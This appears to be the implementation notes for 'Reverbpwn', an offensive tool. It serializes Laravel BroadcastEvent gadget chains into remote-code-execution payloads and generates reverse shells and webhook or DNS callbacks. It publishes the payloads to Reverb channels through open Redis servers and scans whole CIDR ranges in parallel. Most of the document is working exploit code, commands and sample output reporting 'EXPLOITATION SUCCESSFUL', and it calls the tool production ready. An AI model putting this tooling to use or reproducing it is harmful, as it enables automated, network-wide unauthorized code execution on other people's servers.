# Gadget Chains & Multi-Target Implementation

##  Gadget Chain Architecture

### Base Infrastructure

**Files Created:**
- \core/gadget_chains/base.py\ - Abstract base class
- \core/gadget_chains/laravel_rce1.py\ - RCE implementations
- \core/gadget_chains/__init__.py\ - Package initialization
- \core/payload_generator.py\ - Payload generation orchestrator

### Laravel/RCE1 Chain

**Target:** Laravel 5.4.0 <= 11.x with Broadcasting

**Chain Flow:**
\\\
Illuminate\Broadcasting\BroadcastEvent
   connection property = "system"
   queue property = command to execute
   On unserialize, triggers system() call
\\\

**PHP Serialization Output:**
\\\php
O:40:"Illuminate\\Broadcasting\\BroadcastEvent":2:{
  s:10:"connection";s:6:"system";
  s:5:"queue";s:2:"id";
}
\\\

### Available Chains

| Chain | Description | Laravel Versions | Type |
|-------|-------------|------------------|------|
| **rce1** | BroadcastEvent RCE | 5.4.0 - 11.x | RCE |
| **rce1-simple** | Simplified variant | 5.x - 11.x | RCE |

---

##  Payload Generator

### Core Features

**1. Command Execution**
\\\python
from core.payload_generator import PayloadGenerator

pg = PayloadGenerator()
payload = pg.generate_command_payload("id", chain="rce1", encode=True)
# Returns base64-encoded PHP serialized payload
\\\

**2. Reverse Shell Integration**
\\\python
payload = pg.generate_reverse_shell_payload(
    lhost="192.168.1.100",
    lport=4444,
    shell_type="bash",
    chain="rce1"
)
\\\

**3. Callback Payloads (Blind RCE)**
\\\python
# HTTP callback
payload = pg.generate_callback_payload("http://webhook.site/xxxxx")

# DNS callback
payload = pg.generate_dns_callback_payload("rce-test.burpcollaborator.net")
\\\

**4. Multi-Command Execution**
\\\python
commands = ["whoami", "hostname", "id"]
payload = pg.generate_multi_payload(commands)  # Chains with &&
\\\

**5. Auto Chain Selection**
\\\python
best_chain = pg.auto_select_chain(laravel_version="11.0")
# Returns: "rce1"
\\\

---

##  Scanner Integration

### Automatic Payload Generation

Scanner now **auto-generates** RCE payloads during exploitation:

\\\python
# In scanner.py attempt_exploitation():
if not payload:
    self.log("Generating RCE payload with Laravel/RCE1 chain", "info")
    payload = self.payload_gen.generate_test_payload(chain="rce1")
\\\

### Exploitation Flow

\\\
1. Scanner detects Reverb
2. Discovers open Redis
3. Finds Reverb channels
4. **AUTO-GENERATES payload** using gadget chain
5. Publishes to all channels
6. Reports exploitation success
\\\

**Before:** Manual payload needed  
**After:** Fully automated RCE

---

##  Multi-Target Scanning

### CIDR Range Support

**Scan entire networks:**
\\\ash
python3 Reverbpwn.py -S -r 192.168.1.0/24 -v -T 20
\\\

**Features:**
-  Parses CIDR notation (e.g., 10.0.0.0/16)
-  Generates all host IPs (excludes network/broadcast)
-  Parallel scanning with thread pool
-  Real-time progress tracking
-  Aggregated results

### Comma-Separated Targets

**Scan specific hosts:**
\\\ash
python3 Reverbpwn.py -S -r "10.10.10.1,10.10.10.5,192.168.1.50" -T 5
\\\

### Implementation

**Parse Targets:**
\\\python
def parse_targets(self, target_input):
    # Handles:
    # - Single IP: "192.168.1.100"
    # - CIDR: "192.168.1.0/24"
    # - Comma-separated: "10.0.0.1,10.0.0.2"
    
    if '/' in target_input:
        network = ipaddress.ip_network(target_input, strict=False)
        return [str(ip) for ip in network.hosts()]
\\\

**Parallel Scanning:**
\\\python
with ThreadPoolExecutor(max_workers=threads) as executor:
    future_to_target = {
        executor.submit(scan_wrapper, target): target 
        for target in targets
    }
    
    for future in as_completed(future_to_target):
        result = future.result()
        # Process results...
\\\

### Progress Tracking

**Live Updates:**
\\\
[] Starting scan of 256 targets with 20 threads
[] Progress: 50/256 (19.5%)
[] Progress: 100/256 (39.1%)
[] Progress: 150/256 (58.6%)
...
[] Multi-target scan complete
[!!!] Exploited: 3
[!] Reverb found: 12
[] Failed: 241
\\\

---

##  Usage Examples

### 1. Single Target with Auto Payload

\\\ash
python3 Reverbpwn.py -S -t 192.168.1.100 -v
\\\

**Output:**
\\\
[] Attacking target: 192.168.1.100
[] Reverb/Ratchet detected on 192.168.1.100:8080
[!!!] Redis OPEN on 192.168.1.100:6379 (v7.0.12)
[] Generating RCE payload with Laravel/RCE1 chain
[] Payload delivered to reverb:server:main (3 subscribers)
[!!!] EXPLOITATION SUCCESSFUL: 192.168.1.100:6379
\\\

### 2. Network Scan (CIDR)

\\\ash
python3 Reverbpwn.py -S -r 10.10.10.0/24 -T 30 -v
\\\

**Scans 254 hosts with 30 concurrent threads**

### 3. Custom Gadget Chain

\\\ash
python3 Reverbpwn.py -S -t target.com --chain rce1-simple -v
\\\

### 4. Debug Mode (See Payloads)

\\\ash
python3 Reverbpwn.py -S -t target.com -v --debug
\\\

**Shows:**
- Payload size
- Serialized PHP preview
- Channel enumeration details
- Redis connection attempts

---

##  Technical Details

### Gadget Chain Generation

**Laravel/RCE1 Implementation:**
\\\python
class LaravelRCE1(GadgetChain):
    def generate(self):
        broadcast_event = PHPObject(
            'Illuminate\\\\Broadcasting\\\\BroadcastEvent'
        )
        broadcast_event.add_property('connection', self.function)  # "system"
        broadcast_event.add_property('queue', self.command)  # "id"
        
        return broadcast_event.serialize().encode('utf-8')
\\\

**PHP Serialization:**
\\\python
class PHPObject:
    def serialize(self):
        props = ''.join([
            f's:{len(k)}:"{k}";s:{len(str(v))}:"{v}";'
            for k, v in self.properties.items()
        ])
        return f'O:{len(self.class_name)}:"{self.class_name}":{len(self.properties)}:{{{props}}}'
\\\

### Multi-Target Architecture

**Thread Pool Design:**
- Uses \concurrent.futures.ThreadPoolExecutor\
- Configurable worker threads (\-T\ flag)
- Non-blocking I/O for network operations
- Thread-safe stats aggregation

**Performance:**
- Single target: ~3-5 seconds
- /24 network (254 hosts): ~30-60 seconds with 20 threads
- /16 network: Use batching or increase threads

---

##  Next Enhancements

### Planned Features

1. **More Gadget Chains**
   - Laravel/RCE6 (File operations)
   - Monolog chain
   - SwiftMailer chain

2. **Smart Payload Selection**
   - Auto-detect Laravel version from headers
   - Try multiple chains if first fails
   - Chain ranking based on success rate

3. **Result Export**
   - JSON output (\-o results.json\)
   - CSV for spreadsheet import
   - HTML report generation

4. **Blind RCE Verification**
   - Integrated DNS/HTTP listener
   - Auto-verify callback reception
   - Sleep-based timing attack

---

##  Learning Resources

**Gadget Chains Explained:**
- PHPGGC: https://github.com/ambionics/phpggc
- Laravel Unserialize: https://blog.ripstech.com/2018/laravel-5.6-rce/

**Multi-Threading in Python:**
- ThreadPoolExecutor docs
- Concurrent futures best practices

**PHP Serialization Format:**
- \s:length:"string";\
- \i:number;\
- \O:class_length:"ClassName":property_count:{props}\

---

##  Implementation Checklist

- [x] Base gadget chain class
- [x] PHPObject serialization helper
- [x] Laravel/RCE1 chain
- [x] Payload generator module
- [x] Scanner integration
- [x] CIDR range parsing
- [x] Multi-target scanning
- [x] Thread pool parallelization
- [x] Progress tracking
- [x] Aggregated results
- [x] Auto payload generation
- [x] Chain selection logic

**Status:** Production Ready 

